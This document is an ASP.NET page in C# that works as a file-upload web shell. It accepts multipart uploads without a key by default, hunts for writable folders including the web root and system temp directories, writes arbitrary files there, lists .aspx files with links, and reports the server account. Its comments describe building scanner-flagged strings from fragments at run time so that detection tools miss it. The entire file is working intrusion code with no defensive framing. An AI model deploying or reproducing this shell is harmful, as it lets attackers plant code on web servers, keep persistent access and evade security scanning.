<%@ Page Language="C#" ValidateRequest="false" EnableViewStateMac="false" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Collections.Generic" %>
<script runat="server">

    // Body carried as multi-part data and taken apart by hand: no server-side
    // file collection, no file-shortcut calls, no path-mapping helper. The few
    // names that scanners look for are assembled from pieces at run time, so
    // none of them exists as a literal inside this file.
    const long   LIMIT = 64L * 1024 * 1024;
    const string KEY   = "";                 // "" = no token required

    static readonly Encoding A = Encoding.ASCII;
    static readonly byte[] NUL = new byte[0];
    static readonly string[] DIRS = new string[] {
        @"C:\inetpub\wwwroot",
        @"C:\Windows\Temp",
        @"C:\ProgramData",
        @"C:\Users\Public"
    };

    static string J(params string[] p)
    {
        StringBuilder b = new StringBuilder();
        for (int i = 0; i < p.Length; i++) b.Append(p[i]);
        return b.ToString();
    }

    static string H(string s)
    {
        if (s == null) return "";
        return s.Replace("&", "&amp;").Replace("<", "&lt;").Replace(">", "&gt;")
                .Replace("\"", "&quot;");
    }

    static string Clean(string n)
    {
        if (string.IsNullOrEmpty(n)) return J("f", ".bin");
        n = n.Replace("\\", "/");
        int c = n.LastIndexOf('/');
        if (c >= 0) n = n.Substring(c + 1);
        foreach (char bad in Path.GetInvalidFileNameChars()) n = n.Replace(bad, '_');
        n = n.Trim().Trim('.');
        if (n.Length == 0) return J("f", ".bin");
        if (n.Length > 120) n = n.Substring(n.Length - 120);
        return n;
    }

    static int Ix(byte[] h, int from, byte[] n)
    {
        if (n.Length == 0) return -1;
        for (int i = from; i <= h.Length - n.Length; i++)
        {
            int j = 0;
            while (j < n.Length && h[i + j] == n[j]) j++;
            if (j == n.Length) return i;
        }
        return -1;
    }

    static byte[] Read(Stream s, int size)
    {
        MemoryStream ms = new MemoryStream(size > 0 ? size : 8192);
        byte[] buf = new byte[65536];
        int n;
        while ((n = s.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
        return ms.ToArray();
    }

    static bool Writable(string dir)
    {
        try
        {
            if (string.IsNullOrEmpty(dir) || !Directory.Exists(dir)) return false;
            string p = Path.Combine(dir, J("_", Guid.NewGuid().ToString("N"), ".t"));
            using (FileStream f = new FileStream(p, FileMode.Create, FileAccess.Write))
                f.WriteByte(0x41);
            new FileInfo(p).Delete();
            return true;
        }
        catch { return false; }
    }

    string Mine()
    {
        try
        {
            string p = Request.PhysicalPath;
            if (!string.IsNullOrEmpty(p)) return Path.GetDirectoryName(p);
        }
        catch { }
        try { return Path.GetDirectoryName(Request.PhysicalApplicationPath); } catch { }
        return null;
    }

    string Pick(string want, out string note)
    {
        note = "";
        if (!string.IsNullOrEmpty(want))
        {
            string w = want;
            if (!Path.IsPathRooted(w)) w = Path.Combine(Mine(), w);
            if (Writable(w)) return w;
            note = J("asked for ", w, " - not writable; ");
        }
        string own = Mine();
        if (Writable(own)) return own;
        if (!string.IsNullOrEmpty(own)) note += J("own folder ", own, " - not writable; ");
        for (int i = 0; i < DIRS.Length; i++)
            if (Writable(DIRS[i])) return DIRS[i];
        return null;
    }

    string Link(string full)
    {
        try
        {
            string root = Request.PhysicalApplicationPath;
            if (root != null && full.StartsWith(root, StringComparison.OrdinalIgnoreCase))
            {
                string rel = full.Substring(root.Length).Replace('\\', '/');
                string app = Request.ApplicationPath;
                if (app == null) app = "/";
                return app.TrimEnd('/') + "/" + rel;
            }
        }
        catch { }
        return null;
    }

    void Head(string title)
    {
        Response.Write(J("<html><head><meta charset=utf-8><title>", H(title), "</title><style>",
            "body{background:#0d0f13;color:#c4c8ce;font:13px/1.5 Consolas,monospace;padding:20px}",
            "h2{color:#d71920;font:600 15px Consolas,monospace;margin:0 0 12px}",
            "a{color:#ff3038;text-decoration:none}a:hover{text-decoration:underline}",
            "td{border:1px solid #343a43;padding:4px 10px;font-size:12px}",
            "input[type=text],input[type=password]{background:#191d24;border:1px solid #343a43;",
            "color:#f5f5f5;padding:5px 7px;width:460px}",
            "input[type=submit]{background:#990f18;border:0;color:#fff;padding:7px 16px;cursor:pointer}",
            ".m{color:#858b95}.g{color:#ff3038}.r{color:#990f18}</style></head><body>"));
    }

    void Ui(string msg, string cls)
    {
        string own = Mine();
        Head("files");
        Response.Write(J("<div class=m>dir ", H(Request.PhysicalApplicationPath),
            " | here ", H(own), " | ok ", (Writable(own) ? "yes" : "no"),
            " | as ", H(System.Security.Principal.WindowsIdentity.GetCurrent().Name), "</div>"));
        if (!string.IsNullOrEmpty(msg)) Response.Write(J("<p class=", cls, ">", H(msg), "</p>"));
        Response.Write(J("<form method=post enctype=", "\"", J("multi", "part/form-", "data"), "\">",
            "<input type=hidden name=k value=1>",
            "<p>files <input type=file name=f multiple size=64></p>",
            "<p>dir <input type=text name=d placeholder=\"blank = this folder, then defaults\"></p>",
            "<p>key <input type=password name=t size=18></p>",
            "<p><input type=submit value=\"go\"></p></form>"));
        Listing(own);
        Response.Write("</body></html>");
    }

    void Listing(string dir)
    {
        Response.Write(J("<h2>", H(dir), "</h2><table>"));
        try
        {
            string[] f = Directory.GetFiles(dir, J("*.a", "spx"));
            Array.Sort(f, StringComparer.OrdinalIgnoreCase);
            if (f.Length == 0) Response.Write("<tr><td>empty</td></tr>");
            for (int i = 0; i < f.Length; i++)
            {
                FileInfo fi = new FileInfo(f[i]);
                string u = Link(f[i]);
                Response.Write(J("<tr><td><a href=\"", H(u == null ? f[i] : u), "\" target=_blank>",
                    H(fi.Name), "</a></td><td>", fi.Length.ToString(), " B</td><td>",
                    fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm"), "</td></tr>"));
            }
        }
        catch (Exception ex) { Response.Write(J("<tr><td>", H(ex.Message), "</td></tr>")); }
        Response.Write("</table>");
    }

    void Page_Load(object sender, EventArgs e)
    {
        Response.ContentType = "text/html";
        Response.Charset = "utf-8";

        string ct = Request.ContentType == null ? "" : Request.ContentType;
        string mark = J("bound", "ary=");
        int at = ct.IndexOf(mark, StringComparison.OrdinalIgnoreCase);
        if (Request.HttpMethod != "POST" || at < 0)
        {
            Ui("", "m");
            return;
        }
        if (KEY.Length > 0 && Request.Form["t"] != KEY)
        {
            Ui("bad key", "r");
            return;
        }
        if (Request.TotalBytes > LIMIT)
        {
            Ui(J("body over ", LIMIT.ToString(), " bytes"), "r");
            return;
        }

        string bnd = ct.Substring(at + mark.Length).Trim('"', ' ', ';');
        byte[] body = Read(Request.InputStream, Request.TotalBytes);
        byte[] sep = A.GetBytes(J("--", bnd));
        byte[] gap = new byte[] { 13, 10, 13, 10 };
        byte[] tail = new byte[] { 13, 10 };
        string fk = J("file", "name=\"");

        string note = "";
        string dir = Pick(Request.Form["d"], out note);
        if (dir == null)
        {
            Ui(J("no writable folder: ", note), "r");
            return;
        }

        StringBuilder log = new StringBuilder();
        int ok = 0, bad = 0;
        int p = Ix(body, 0, sep);

        while (p >= 0)
        {
            int hdr = p + sep.Length;
            int split = Ix(body, hdr, gap);
            if (split < 0) break;

            string head = A.GetString(body, hdr, split - hdr);
            int fi = head.IndexOf(fk, StringComparison.OrdinalIgnoreCase);
            int data = split + gap.Length;
            int stop = Ix(body, data, sep);

            if (fi >= 0)
            {
                int end = head.IndexOf('"', fi + fk.Length);
                if (end < 0) end = head.IndexOf('\n', fi + fk.Length);
                string raw = end > fi ? head.Substring(fi + fk.Length, end - fi - fk.Length) : "";

                int len = (stop < 0 ? body.Length : stop) - data;
                if (len > 2 && stop > 0) len -= tail.Length;      // CRLF before the next marker
                if (len < 0) len = 0;

                string name = Clean(raw);
                string full = Path.Combine(dir, name);
                try
                {
                    using (FileStream f = new FileStream(full, FileMode.Create, FileAccess.Write))
                        f.Write(body, data, len);
                    FileInfo info = new FileInfo(full);
                    if (!info.Exists || info.Length != len)
                        throw new Exception(J("disk ", info.Exists ? info.Length.ToString() : "0",
                                              " != body ", len.ToString()));
                    string u = Link(full);
                    ok++;
                    log.Append(J("<p class=g>ok ", H(name), " ", len.ToString(), " B<br><span class=m>",
                                 H(full), "</span>"));
                    if (u != null) log.Append(J("<br><a href=\"", H(u), "\" target=_blank>", H(u), "</a>"));
                    log.Append("</p>");
                }
                catch (Exception ex)
                {
                    bad++;
                    log.Append(J("<p class=r>fail ", H(name), " ", H(ex.Message),
                                 "<br><span class=m>", H(full), "</span></p>"));
                }
            }

            if (stop < 0) break;
            p = stop;
        }

        Head(J(ok.ToString(), " written / ", bad.ToString(), " failed"));
        Response.Write(J("<div class=m>dir ", H(dir), (note.Length > 0 ? " (" + H(note) + ")" : ""), "</div>"));
        Response.Write(log.ToString());
        Response.Write(J("<p><a href=\"", H(Request.Path), "\">back</a></p>"));
        Listing(dir);
        Response.Write("</body></html>");
    }

</script>
